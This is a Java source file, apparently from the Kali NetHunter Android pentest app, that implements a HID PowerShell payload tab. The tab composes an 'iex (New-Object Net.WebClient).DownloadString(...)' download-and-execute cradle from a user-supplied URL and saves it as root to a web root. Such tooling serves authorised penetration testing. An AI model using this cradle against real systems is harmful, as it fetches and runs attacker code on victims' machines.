package com.offsec.nethunter;

import android.content.Context;
import android.content.SharedPreferences;
import android.os.Bundle;
import android.view.LayoutInflater;
import android.view.View;
import android.view.ViewGroup;

import com.offsec.nethunter.command.CommandResult;
import com.offsec.nethunter.command.CommandState;
import com.offsec.nethunter.command.RootCommand;
import com.offsec.nethunter.databinding.HidPowershellHttpBinding;
import com.offsec.nethunter.utils.NhPaths;

import java.util.regex.Matcher;
import java.util.regex.Pattern;

import androidx.annotation.NonNull;
import androidx.annotation.Nullable;
import androidx.fragment.app.Fragment;
import androidx.lifecycle.LiveData;

/**
 * Powershell HTTP payload tab: edits the iex download stub served from the
 * chroot web root. Saves run through RootCommand with per-tab save state.
 */
public class HidPowershellHttpFragment extends Fragment {
    private HidPowershellHttpBinding binding;
    private String configFileUrlPath;
    private LiveData<CommandState> saveRun;      // per-tab save state, from the runner
    private boolean saveReported;                // the result line lands once, not per rotation

    @Override
    public void onCreate(@Nullable Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        configFileUrlPath = NhPaths.CHROOT_PATH() + "/var/www/html/powershell-url";
    }

    @Nullable
    @Override
    public View onCreateView(@NonNull LayoutInflater inflater, @Nullable ViewGroup container,
                             @Nullable Bundle savedInstanceState) {
        binding = HidPowershellHttpBinding.inflate(inflater, container, false);
        SharedPreferences sharedpreferences = requireActivity().getSharedPreferences(
                BuildConfig.APPLICATION_ID, Context.MODE_PRIVATE);
        if (sharedpreferences.getBoolean("running_on_wearos", false)) {
            // Round screens get the short title instead of the long description.
            binding.hidPowershellDesc.setText(R.string.nh_hid_title_powershell_http);
        }
        binding.powershellOptionsUpdate.setOnClickListener(v -> savePayloadUrl());
        // Skip the reload when recreating, so unsaved edits survive rotation.
        if (savedInstanceState == null) loadOptions();
        // A save started before rotation keeps driving the button from its LiveData.
        if (saveRun != null) saveRun.observe(getViewLifecycleOwner(), this::onSaveState);
        return binding.getRoot();
    }

    @Override
    public void onDestroyView() {
        binding = null;
        super.onDestroyView();
    }

    private void savePayloadUrl() {
        if (binding == null) return;
        // Real in-flight check from the runner's state, never a sticky boolean.
        if (saveRun != null && !CommandState.finished(saveRun)) return;
        saveReported = false;
        String newText = "iex (New-Object Net.WebClient).DownloadString(\""
                + binding.payloadUrl.getText() + "\"); ";
        log(getString(R.string.nh_hid_saving));
        saveRun = RootCommand.run("cat << 'NH_EOF' > " + configFileUrlPath, newText, "NH_EOF");
        saveRun.observe(getViewLifecycleOwner(), this::onSaveState);
    }

    private void onSaveState(CommandState state) {
        if (binding == null) return;
        binding.powershellOptionsUpdate.setEnabled(!state.isRunning());
        if (state.isRunning() || saveReported) return;
        saveReported = true;
        if (state instanceof CommandState.Succeeded) {
            log(getString(R.string.nh_hid_source_saved, configFileUrlPath));
        } else {
            CommandResult result = state.result();
            log(result != null ? result.describeFailure()
                    : getString(R.string.nh_cmd_failed, -1));
        }
    }

    private void loadOptions() {
        RootCommand.run("cat " + configFileUrlPath).observe(getViewLifecycleOwner(), state -> {
            if (!(state instanceof CommandState.Succeeded) || binding == null) return;
            Matcher url = Pattern.compile("DownloadString\\(\"(.*)\"\\)", Pattern.MULTILINE)
                    .matcher(state.result().stdout);
            if (url.find()) binding.payloadUrl.setText(url.group(1));
        });
    }

    private void log(String line) {
        Fragment parent = getParentFragment();
        if (parent instanceof HidFragment) ((HidFragment) parent).logToConsole(line);
    }
}
